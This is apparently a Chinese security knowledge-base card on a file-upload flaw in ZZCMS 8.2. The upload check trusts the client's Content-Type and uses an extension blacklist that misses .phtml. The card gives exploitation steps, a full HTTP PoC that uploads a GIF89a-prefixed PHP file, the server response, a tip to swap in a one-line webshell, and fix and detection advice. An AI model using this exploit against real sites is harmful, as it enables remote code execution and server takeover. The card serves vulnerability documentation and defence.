---
id: web-generic-file-upload-zzcms-uploadimg-phtml-extension-blacklist-bypass
title: ZZCMS uploadimg.php 上传：客户端 Content-Type 白名单可伪造 + 后缀黑名单只查 php/asp/jsp 漏 phtml，GIF89a 头 .phtml 图片马落 uploadfiles 目录由 Apache 按 PHP 解析
type: scenario
domain: web
path: web/generic/file-upload
technique: zzcms-uploadimg-phtml-extension-blacklist-bypass
tags:
- file-upload
- zzcms
- php
- phtml
- blacklist-bypass
- mime-check
- image-horse
- getshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: ZZCMS 8.2（原文标题与审计版本）
verification:
  verified_by: verifier-V1478
  verified_at: '2026-12-21T16:03:45+08:00'
  notes: 已对照正文与图08/09核对：upfile 依次 is_uploaded_file、max_file_size、in_array($_FILES[type],uptypes)（客户端 Content-Type 可伪造）、后缀黑名单 strpos php/asp/jsp（$hzm 用 substr(name,strpos(name,点)) 取第一个点后整段），漏 phtml；图08 请求 filename=1.phtml、Content-Type image/jpeg、内容 GIF89a+phpinfo、字段 g_fu_image[]；响应 Warning imagecreatefromgif(...uploadfiles/2018/02/20180212150330995.phtml is not a valid GIF file, line 67)、imagecopyresampled(line 82)、imagedestroy(line 90)，末尾 valueFormWindow 回传 uploadfiles/2018-02/20180212150330995.phtml；图09 磁盘 uploadfiles/2018-02 下 .phtml 与 _small.phtml 均一致。已将登录前提改为原文演示为普通用户 test 登录态、上传接口是否强制登录以版本为准。affected_versions 按原文标题 zzcms8.2 设置。dedup：apache-alternate-php-extension 通用卡与其它 CMS 上传卡非同链。未实测。
url: /docs/web/generic/file-upload/web-generic-file-upload-zzcms-uploadimg-phtml-extension-blacklist-bypass/
draft: false
kb_aliases:
- ZZCMS phtml 上传
- ZZCMS uploadimg.php getshell
- phtml 黑名单绕过
- uploadimg phtml webshell
- GIF89a phtml 图片马
- upfile 后缀黑名单漏 phtml
---

## 一句话结论

ZZCMS `/uploadimg.php` 的 `upfile()` 用 `in_array($this->fileName["type"], $this->uptypes)` 校验文件类型——`type` 来自上传请求的 Content-Type，客户端可任意伪造 `image/jpeg`；后缀用黑名单 `strpos($hzm,"php")/asp/jsp` 拦截，却漏了 `phtml`。上传 `filename="1.phtml"`、Content-Type: image/jpeg、内容为 `GIF89a` + `<?php ... ?>`（原文演示为普通用户 test 登录态）即可落盘到 `uploadfiles/YYYY-MM/<时间戳>.phtml`（并生成 `_small.phtml`），Apache 默认把 `.phtml` 当 PHP 解析，直接得 WebShell。

## 原理

- `upfile()` 校验顺序：`is_uploaded_file` 存在性 → 大小 `max_file_size` → `in_array($this->fileName["type"], $this->uptypes)`（`$_FILES['type']` 即请求里的 Content-Type，随 multipart 报文自带，伪造 `image/jpeg`/`image/gif` 即过）→ 后缀黑名单。
- 后缀判断：`$hzm = strtolower(substr($name, strpos($name, ".")))` 取文件名第一个点之后的整段（如 `a.php.gif` 仍含 php）；命中 `php`/`asp`/`jsp` 任一子串即弹窗退出。`phtml` 不含这三个子串 → 放行。
- 上传后对图片做二次处理（GenerateSmallImage 一类：`imagecreatefromgif`/`imagecopyresampled`/`imagedestroy`，`uploadimg.php` 约 67~90 行）：因为文件不是合法 GIF 会抛 PHP Warning，但文件本身已在验证通过后被移入 `uploadfiles/YYYY-MM/` 并以原后缀保存（同时生成 `_small.<后缀>`），响应里的 `parent.window.opener.valueFormWindow('uploadfiles/2018-02/20180212150330995.phtml')` 直接回传上传路径。
- Apache 的 `AddType`/默认 mime 配置通常把 `.phtml` 交给 PHP 解析（同 php/php3/php5 一类可替换后缀），因此 `.phtml` 内容被当 PHP 执行。

## 触发条件

- 原文演示为普通用户 test 的登录态（Cookie 含 UserName/PassWord）；`/uploadimg.php` 是否强制登录以目标版本校验为准（原文未单独说明；uploadimg_form.php 为前台表单）。
- Web 服务器为 Apache（或同样把 .phtml 交 PHP 解析的配置），uploadfiles 目录可访问且不禁止脚本执行。
- 上传目录可写。

## 利用步骤

1. 登录普通用户（如 test）打开 `/uploadimg_form.php`，进入图片上传表单。
2. 抓包上传请求（字段 `g_fu_image[]`），改 filename 为 `1.phtml`、Content-Type 为 `image/jpeg`，文件内容以 `GIF89a` 开头并带 PHP 代码，例如 `GIF89a <?php phpinfo();?>`。
3. 发送后响应里出现 `imagecreatefromgif(...): ... is not a valid GIF file` 等 Warning 属正常，关键看脚本把上传路径回显给 `parent.window.opener.valueFormWindow('uploadfiles/YYYY-MM/<时间戳>.phtml')`。
4. 访问 `/uploadfiles/YYYY-MM/<时间戳>.phtml` 验证执行；把 `phpinfo()` 换成一句话即可交互控制。
5. 备选：用命令行合并生成图片马（如 `copy test.jpg/b+test.php shell.jpg`），再借同一上传点或其它入口利用。

## PoC

```http
POST /uploadimg.php HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary1wDnPmiKcS529Cy
Cookie: PHPSESSID=...; UserName=test; PassWord=098f6bcd4621d373cade4e832627b4f6

------WebKitFormBoundary1wDnPmiKcS529Cy
Content-Disposition: form-data; name="g_fu_image[]"; filename="1.phtml"
Content-Type: image/jpeg

GIF89a <?php phpinfo();?>
------WebKitFormBoundary1wDnPmiKcS529Cy
Content-Disposition: form-data; name="Submit"

提交
------WebKitFormBoundary1wDnPmiKcS529Cy--
```

成功响应（节选）：

```text
Warning: imagecreatefromgif() ... 'uploadfiles/2018/02/20180212150330995.phtml' is not a valid GIF file ...
<script language=javascript>parent.window.opener.valueFormWindow('uploadfiles/2018-02/20180212150330995.phtml');parent.window.close();</script>
```

## 变体与关联

- 关联：[[web-generic-file-upload-apache-alternate-php-extension]]（黑名单漏 phtml/pht/php3 的通用卡）。
- 关联：[[web-generic-file-upload-weiphp5-file-upload-root-noauth-extension-bypass]]（另一 CMS 只 ban php 用 phtml 绕过）。
- 关联：[[web-generic-xss-zzcms-uploadimg-form-get-hidden-input-reflection]]（同 uploadimg_form.php 页面的反射型 XSS）。
- 变体：大小写/多点后缀（`1.pHpml` 等）与后缀黑名单的其它漏网后缀（pht、php3、php5、phtml）。
- 边界：服务器把 .phtml 不交 PHP 解析（如 Nginx 仅 php-fpm 处理 .php）、上传目录禁脚本或被移走存储时失效。

## 检测与防御

- 修复：后缀改白名单（jpg/jpeg/png/gif/bmp）并 `strtolower` 后做完整扩展名比较；不要用客户端 `$_FILES['type']` 做类型判断，改用 `finfo`/`getimagesize`/`imagecreatefrom*` 服务端校验。
- 修复：上传文件重命名为随机名 + 固定图片后缀；图片二次编码（re-encode）以销毁附加内容；上传目录禁止 PHP 解析（Apache 用 `php_admin_flag engine off` 或移除 .phtml 处理器）。
- 检测：上传文件名后缀不在图片白名单、Content-Type 与内容不符；uploadfiles 目录新增 .phtml/.pht 等可执行后缀文件；携带 `GIF89a` 且后接 `<?php` 的文件体。
